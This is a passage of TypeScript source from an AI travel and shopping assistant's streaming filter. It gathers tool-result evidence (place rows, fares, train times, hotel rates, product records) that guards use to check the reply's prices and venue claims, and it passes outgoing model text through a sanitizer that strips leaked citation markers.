                if (pageEvidenceTexts.length < 60) pageEvidenceTexts.push(...pageTexts({ pages }))
              }
            }
            if (toolName === 'search_places') {
              const results = res.result?.results
              if (Array.isArray(results)) newPlaces = results
              /**
               * 🚨 READ FROM THE TOOL, NEVER RE-DERIVED HERE.
               *
               * `searchPlaces` stamps this from the provider's rows before enrichment runs.
               * Recomputing it locally would be a second classifier free to disagree with the
               * one that actually saw the response — and the older `results?.length` reading
               * available here cannot see WHY the array is empty.
               *
               * The fallback is `has_results` only when rows exist, so a result from an older
               * shape without the field degrades to today's behaviour rather than to silence.
               */
              placeSearchStatus = res.result?.place_search_status
                ?? (Array.isArray(results) && results.length > 0 ? 'has_results' : 'empty')
              // A5: the only evidence a food/spa price may trace to.
              hadPlaceSearch = true
              const priceSnips = res.result?.price_search_results
              if (Array.isArray(priceSnips)) {
                snippetPrices.push(...pricesFromSnippets(priceSnips.map(r => `${r.title ?? ''} ${r.snippet ?? ''}`)))
                // Keep the ENTITY-scoped prices separately. A snippet is only
                // entity-scoped when its own text named exactly one place —
                // `searchPlaces` made that call with the audited matcher.
                for (const r of priceSnips) {
                  const scoped = r as { title?: string; snippet?: string; evidence_scope?: string; evidence_about?: string }
                  if (scoped.evidence_scope !== 'entity' || !scoped.evidence_about) continue
                  const prices = pricesFromSnippets([`${scoped.title ?? ''} ${scoped.snippet ?? ''}`])
                  if (prices.length === 0) continue
                  const bucket = snippetPricesByEntity.get(scoped.evidence_about) ?? []
                  bucket.push(...prices)
                  snippetPricesByEntity.set(scoped.evidence_about, bucket)
                }
                // An entity-scoped snippet whose link is a DIRECT page for that
                // venue is the only thing that can support a ticket-sale claim.
                for (const r of priceSnips) {
                  const scoped = r as { link?: string; evidence_scope?: string; evidence_about?: string }
                  if (scoped.evidence_scope !== 'entity' || !scoped.evidence_about) continue
                  if (isDirectTicketUrl(scoped.link)) ticketablePlaces.add(scoped.evidence_about)
                }
                // The same entity-scoped snippets are also the only text that can
                // support a claim about how popular THAT place is.
                for (const r of priceSnips) {
                  const scoped = r as { title?: string; snippet?: string; evidence_scope?: string; evidence_about?: string }
                  if (scoped.evidence_scope !== 'entity' || !scoped.evidence_about) continue
                  const bucket = placeEntityTexts.get(scoped.evidence_about) ?? []
                  bucket.push(`${scoped.title ?? ''} ${scoped.snippet ?? ''}`)
                  placeEntityTexts.set(scoped.evidence_about, bucket)
                }
              }
              for (const o of res.result?.order_search_results ?? []) {
                if (o.evidence_scope === 'entity' && o.evidence_about) orderablePlaces.add(o.evidence_about)
              }
              for (const row of (Array.isArray(results) ? results : []) as Array<Record<string, unknown>>) readRowEvidence(row)
              if (Array.isArray(priceSnips)) {
                for (const r of priceSnips) placeTexts.push(`${r.title ?? ''} ${r.snippet ?? ''}`)
              }
            }
            if (toolName === 'search_products') {
              // BOTH provider paths — see `addSpecRecords`. `shopping_results`
              // is the organic fallback's name for the structured array;
              // `search_results` is where the primary /shopping path puts it.
              addSpecRecords(res.result?.shopping_results)
              addSpecRecords(res.result?.search_results)
            }
            // P0 travel guard evidence: the ONLY live, structured travel price we
            // have. get_flight_prices returns `flights[].price_vnd` on success and
            // no price at all on error/missing-token, so an empty travelFares means
            // "no live fare" and the guard redacts every fare the model states.
            // 29/10: the trains a rail route page states (`train_schedule`, get_transport_options) are structured fetched evidence like
            // a flight's price: each train's lowest fare and its departure / arrival times may be restated. The party's total is that
            // fare times the travellers (2–9, one booking's cap): "675.000đ/người — khoảng 1.350.000đ/2 người" was cut live on 29/10.
            if (toolName === 'get_transport_options') {
              const rows = (res.result as { train_schedule?: { rows?: Array<{ price_from_vnd?: unknown; depart?: unknown; arrive?: unknown }> } } | undefined)?.train_schedule?.rows
              if (Array.isArray(rows)) {
                for (const row of rows) {
                  if (typeof row?.price_from_vnd === 'number') for (let k = 1; k <= MAX_PASSENGERS_PER_BOOKING; k++) travelFares.push(row.price_from_vnd * k)
                  for (const t of [row?.depart, row?.arrive]) if (typeof t === 'string') for (const s of scheduleTimesIn(t)) travelTimes.add(s)
                  // 30/10: the journey time the row implies ("mất khoảng 12h35"), which the guard reads as a clock-shaped token.
                  if (typeof row?.depart === 'string' && typeof row?.arrive === 'string') { const d = journeyTimeOf(row.depart, row.arrive); if (d) travelTimes.add(d) }
                }
              }
            }
            if (toolName === 'get_flight_prices') {
              const flights = (res.result as { flights?: Array<{ price_vnd?: number }> } | undefined)?.flights
              if (Array.isArray(flights)) {
                for (const f of flights) if (typeof f?.price_vnd === 'number') travelFares.push(f.price_vnd)
              }
            }
            // C1 (2026-09-20): the SCHEDULE + TICKET unit. A coach / rail turn has no structured
            // fare, but its rows (Serper snippets: "khởi hành 22:00 · vé 250.000đ") ARE fetched
            // evidence: a fare or a time the prose states may be restated iff it traces to one of
            // them. Snippet amounts join `travelFares`; snippet times join `travelTimes`.
            if (toolName === 'get_transport_options' || toolName === 'get_flight_prices') {
              const r = res.result as { bus_search_results?: Array<{ title?: string; snippet?: string }>; train_search_results?: Array<{ title?: string; snippet?: string }> } | undefined
              for (const row of [...(r?.bus_search_results ?? []), ...(r?.train_search_results ?? [])]) {
                const text = `${row?.title ?? ''} ${row?.snippet ?? ''}`
                for (const c of extractMoneyClaims(text)) { if (c.currency === 'VND') { travelFares.push(c.lo); if (c.hi !== c.lo) travelFares.push(c.hi) } }
                for (const t of scheduleTimesIn(text)) travelTimes.add(t)
              }
            }
            if (toolName === 'get_hotel_prices') {
              // 29/10 (localhost, Agoda Lite ON): a nightly rate the realtime layer FETCHED for these dates (`realtime_results`, a fresh price
              // only) is live structured evidence like a flight's price_vnd; the travel guard emptied the reply's price table and wrote "Giá
              // phòng theo ngày mình chưa xác nhận được". The stay's total (the rate × its nights, `stay_nights`) is evidence too. Nothing is
              // added when no realtime provider answered (every flag OFF by default).
              for (const row of ((res.result as { realtime_results?: unknown } | undefined)?.realtime_results ?? []) as Array<Record<string, unknown>>) {
                if (typeof row?.price !== 'number' || !(row.price > 0)) continue
                travelFares.push(row.price)
                if (typeof row.stay_nights === 'number' && row.stay_nights > 1 && row.stay_nights <= 30) travelFares.push(row.price * row.stay_nights)
              }
              // A hotel's star class and its "cách X 900 m" come from the row's own
              // snippet, never a structured field — so the snippet IS the evidence
              // for those numbers. Without this the place guard would redact a
              // grounded "khách sạn 3 sao" as if the model had invented it.
              for (const row of (res.result?.search_results ?? []) as Array<Record<string, unknown>>) {
                for (const k of ['snippet', 'title']) {
                  if (typeof row[k] === 'string') placeTexts.push(row[k] as string)
                }
              }
            }
            // VnExpress editorial (`travel_editorial`, any travel tool): retrieved TEXT, the
            // same standing as a hotel snippet for the place guard — a quality or distance
            // the article states may be restated. It is NOT a price source: `travelFares`
            // and `snippetPrices` are not read from it, so a fare or fee in an article
            // stays exactly as unsupported as it was — the guards redact it.
            for (const e of (res.result?.travel_editorial ?? []) as Array<Record<string, unknown>>) {
              for (const k of ['title', 'summary', 'extract']) {
                if (typeof e[k] === 'string') placeTexts.push(e[k] as string)
              }
            }
            if (toolName === 'get_hotel_prices' || toolName === 'search_products') {
              // Neither has a 'name'-shaped results[] — search_results is the primary content
              // instead, with 'title' standing in for the place name. Raw titles are "Hotel
              // Name - City - Booking.com"-style; the AI writes just "Hotel Name", so take the
              // part before the first " - " to match how it actually gets written.
              const searchResults = res.result?.search_results
              if (Array.isArray(searchResults)) {
                newPlaces = searchResults.map(r => ({ ...r, name: r.title?.split(' - ')[0]?.trim() }))
                // C3-B.10: keep the records verbatim for the money guard. It
                // reads ONLY the structured `price` field, never title/snippet.
                if (toolName === 'search_products') {
                  // Dedupe by link/title so a pre-seeded record and the same
                  // record arriving live count once (CASE C).
                  for (const r of searchResults as EvidenceRecord[]) {
                    const key = r?.link || r?.title
                    if (!key || !productRecords.some(e => (e.link || e.title) === key)) productRecords.push(r)
                  }
                }
              }
              /**
               * 🚨 Phase 4 hotels arrive in `hotel_list`, name-shaped, from Serper `/maps` — and
               * when `/maps` answers there is NO `search_results` at all. Measured 2026-09-18
               * (T2/T8): 18 real hotels with ratings landed here, this branch read none of them,
               * so every sentence naming a hotel was cut as fabricated and the reply degraded to
               * "bạn định check-in ngày nào?". The rows ARE the evidence; read them.
               */
              if (toolName === 'get_hotel_prices') {
                const hotelList = (res.result as { hotel_list?: PlaceLike[] } | undefined)?.hotel_list
                if (Array.isArray(hotelList) && hotelList.length > 0) {
                  newPlaces = [...newPlaces, ...hotelList.filter(h => typeof h?.name === 'string' && h.name)]
                  for (const row of hotelList as Array<Record<string, unknown>>) readRowEvidence(row)
                }
              }
            }
            // ACCUMULATE across EVERY place-tool call, not just the last one: a trip plan runs
            // several searches (hotels, food, attractions) and each plan item must be able to
            // match its own photo. Dedupe by name; if a later call carries a photo for a name we
            // saw without one, upgrade to the entry that has the photo. Same helper the seed
            // uses, so seeded + live evidence for one place merges instead of duplicating.
            mergePlaces(newPlaces)
            if (toolName === 'search_places' || toolName === 'get_hotel_prices') lastPlaceRows = newPlaces.length
          } catch { /* ignore */ }
          // B12 — a tool result closes the step. Whatever the model says next is a new paragraph,
          // not a continuation of the sentence it left off on.
          awaitingPostToolText = true
          controller.enqueue(encoder.encode(line + '\n'))
          // A1(a)+(b): the rows are in and the model has not written a word yet — say so, and put
          // the engine's set on the fold NOW (`preliminary`, unranked, no pick, no photos). Once
          // per turn: a plan turn's later searches would otherwise replace the fold each time.
          // Shopping keeps its own early decision below; hotels have no card and get the text only.
          if (lastPlaceRows !== null && !preliminarySent && bufferMode) {
            preliminarySent = true
            controller.enqueue(encoder.encode('8:' + JSON.stringify([buildProgressAnnotation('found', lang, lastPlaceRows)]) + '\n'))
            // CONSULT_V3 task frame: no preliminary venue cards for a task that does not use places (they would flash, then be retracted).
            const taskNoPlaces = collector?.consultV3 === true && !!collector.taskFrame && !cardsAllowed(collector.taskFrame.kind).places
            const earlyRaw = (EMIT_PLACES_ANNOTATION && !taskNoPlaces && !collector?.shoppingMarker && collector?.placesRecommendations?.length)
              ? buildPlacesLiveView(collector.placesRecommendations, { mapsSearchUrl: collector.placesMapsUrl, shown: CARDS_SHOWN, preliminary: true })
              : null
            const early = earlyRaw
            if (early) {
              controller.enqueue(encoder.encode('8:' + JSON.stringify([early]) + '\n'))
              preliminaryCardsSent = true
              console.log(JSON.stringify({ type: 'tappyai_cards_preliminary', items: early.items.length, card1: early.items[0]?.name ?? null, rows: lastPlaceRows }))
            }
          }
          lastPlaceRows = null
          // ── Early shopping decision ───────────────────────────────────────
          //
          // The decision card is FINISHED here. route.ts builds it from the
          // frozen shopping evidence inside the tool's own execute(), so by the
          // time this result frame lands `collector.shoppingMarker` is already
          // complete — grouping, recommendation, prices and seller URLs all
          // settled. Holding it until the end bought nothing: it waited on prose
          // it does not depend on, through a buffer it does not need.
          //
          // So send it now, as text. Text is the only channel that survives
          // reload — the chat renders from and persists `msg.content`, and a
          // tool-result field is gone on the next load. That is why the card
          // travels as a marker at all, and it is why the early copy is a `0:`
          // frame rather than a new frame type the client would have to learn
          // and the reload path would not see.
          //
          // Nothing model-authored rides along: this is the same server-built
          // object as before, emitted earlier and unchanged.
          // M5: under the agent's semantic ranking the card waits for Luna's order (it is sent with the reply).
          // CONSULT_ONE_BRAIN: the same — the card waits for the answer, which names the item it recommends (proseRanking.ts); sent early it was the first search's engine pick.
          if (!earlyShoppingMarkerSent && collector?.shoppingMarker && !collector.semanticRanking && collector.oneBrain !== true) {
            earlyShoppingMarkerSent = true
            earlyMarkerSentText = collector.shoppingMarker + '\n\n'
            controller.enqueue(encoder.encode('0:' + JSON.stringify(earlyMarkerSentText) + '\n'))
          }
        } else if (line.startsWith('d:')) {
          // A1(b): the model is done; what follows is the guards, the photos and the card.
          if (bufferMode && placeToolSeen && !emitted) controller.enqueue(encoder.encode('8:' + JSON.stringify([buildProgressAnnotation('finishing', lang)]) + '\n'))
          // P3-F2: release the live tail (a held-back token, sanitised) before anything else.
          flushLive(controller)
          await emitReconstructed(controller)
          // 16/11: the blocks the model declared (present_blocks) belong to EVERY one-brain turn, not only to a turn that ran a place or product tool. A turn that streamed live (a web lookup
          // only) never reaches the settle path that sends the frame, so its declaration was checked, accepted and then dropped: send it here, once, before the finish frame.
          if (!bufferMode && collector?.oneBrain === true && collector.presentation) {
            const sent = await verifiedPresentation(collector)
            if (sent) {
              collector.sentPresentation = { presentation: sent, links: collector.presentationLinks ?? {} }
              controller.enqueue(encoder.encode('8:' + JSON.stringify([presentationAnnotation(sent, collector.presentationLinks)]) + '\n'))
              console.log(JSON.stringify({ type: 'tappyai_present_blocks', blocks: sent.blocks.map(b => b.type), live: true }))
            }
          }
          // CONSULT_FINAL_SYNTHESIS (Wave 2, default OFF = this block never runs). A LIVE turn (nothing buffered, so no guard above ran) whose model stopped in the middle of its tool loop
          // (finishReason "tool-calls": it used every step calling tools) and streamed NOT ONE word used to end with an empty reply. One honest sentence is sent as the reply, as a text
          // frame like the F-043 tail below; no place or shopping vocabulary. A turn that streamed any text, or that ended for another reason, is not touched.
          if (!bufferMode && consultFinalSynthesisOn() && !/[\p{L}\p{N}]/u.test(liveText) && !/[\p{L}\p{N}]/u.test(liveReleased)) {
            let reason: unknown = null
            try { reason = (JSON.parse(line.slice(2)) as { finishReason?: unknown }).finishReason } catch { reason = null }
            if (reason === 'tool-calls') {
              const tail = lang === 'en'
                ? 'I searched but did not find enough reliable evidence to answer this fully. Tell me more precisely what you need (the year, the source or the aspect) and I will search again.'
                : 'Mình đã tìm nhưng chưa có đủ bằng chứng đáng tin để trả lời đầy đủ câu này. Bạn thử nói rõ hơn phạm vi (năm, nguồn hoặc khía cạnh cần biết) để mình tìm lại nhé.'
              controller.enqueue(encoder.encode('0:' + JSON.stringify(tail) + '\n'))
              liveReleased += tail; liveText += tail; liveFiltered += tail
              console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'empty_reply_neutral', live: true }))
            }
          }
          // Live path of the F-043 backstop: everything already streamed; only the appended
          // text is sent, as one frame, so the persisted message carries it too. Markers the
          // model already streamed sit above it — the client's parsers find them anywhere.
          if (!bufferMode && riskBackstopOn && !riskBackstopRan && liveText) {
            const after = riskBackstopped(liveText, true)
            if (after.length > liveText.length && after.startsWith(liveText.replace(/\s+$/, ''))) {
              const tail = after.slice(liveText.replace(/\s+$/, '').length)
              controller.enqueue(encoder.encode('0:' + JSON.stringify(tail) + '\n'))
              liveReleased += tail // Gate 2 FC-R1: what the client received includes this tail
            }
          }
          releaseHeldStepEnds(controller)
          controller.enqueue(encoder.encode(line + '\n'))
        } else if (agentFlushReleased && line.startsWith('e:')) {
          agentHeldStepEnds.push(line)
        } else {
          controller.enqueue(encoder.encode(line + '\n'))
        }
      }
    },
    async flush(controller) {
      // P3-F2: a stream with no `d:` frame still gets its held-back live tail, sanitised.
      flushLive(controller)
      await emitReconstructed(controller)
      releaseHeldStepEnds(controller)
      if (lineRemainder) controller.enqueue(encoder.encode(lineRemainder + '\n'))
      if (onRawModelText) {
        captureRaw(lineRemainder)
        try { onRawModelText(rawModelText) } catch { /* measurement only — never affects the reply */ }
      }
      // Task 3C: hand the turn's grounded evidence to the caller AFTER the reply
      // is fully emitted, so persisting it can never delay a byte to the user.
      // Deliberately awaited-but-swallowed: a failed write costs the next turn
      // its candidates, never this turn's answer.
      if (onEvidence) {
        try {
          // Presentation tracking is independent of bufferMode: buffered turns
          // resolved it from the reconstructed text above, live turns resolve
          // it here from what was actually streamed.
          if (presentedIds.length === 0) presentedIds = namedHeldIds(liveText)
          // The stored reply is what the client was sent: the same outbound sanitizer as the stream when the flag is on.
          const keptReply = finalReplyText || liveText
          await onEvidence({ places: resolvePlaces(), productRecords, productQueries, presentedNames: [...new Set(presentedNames)], cardOrder: [...cardOrder], presentedIds: [...new Set(presentedIds)], ungroundedNames, replyText: outboundSanitize ? stripModelArtifacts(keptReply) : citeOnly ? stripCitationMarkers(keptReply) : keptReply })
        } catch { /* state is best-effort; the reply already shipped */ }
      }
    },
  })

  /**
   * CONSULT_LUNA_ONE — THE OUTBOUND TEXT SANITIZER (security/outputSanitizer.ts), the last step of THIS filter: every `0:` text frame
   * this filter emits, from any of its emit sites, passes through it; every other frame passes byte for byte. All model text reaches the
   * client through here. The route then adds its own code-built sentences after this point (askAfterStream, areaAskStream,
   * emptyResultStream) — not model text, not filtered here. Live UAT 3 (14/10) M6.1: the model's own citation marker (U+E200 "cite"
   * U+E202 "turn0search0" U+E201) reached the user as "citeturn0search0". The reply text kept in the session (`onEvidence` below)
   * goes through the same `stripModelArtifacts`.
   */
  const readable = outboundSanitize ? body.pipeThrough(transform).pipeThrough(outboundTextSanitizer())
    : citeOnly ? body.pipeThrough(transform).pipeThrough(outboundTextSanitizer(undefined, stripCitationMarkers))
    : body.pipeThrough(transform)
  return new Response(readable, {
    headers: {
      'Content-Type': 'text/event-stream',
      'Cache-Control': 'no-cache',
      'Connection': 'keep-alive',
    },
  })
}
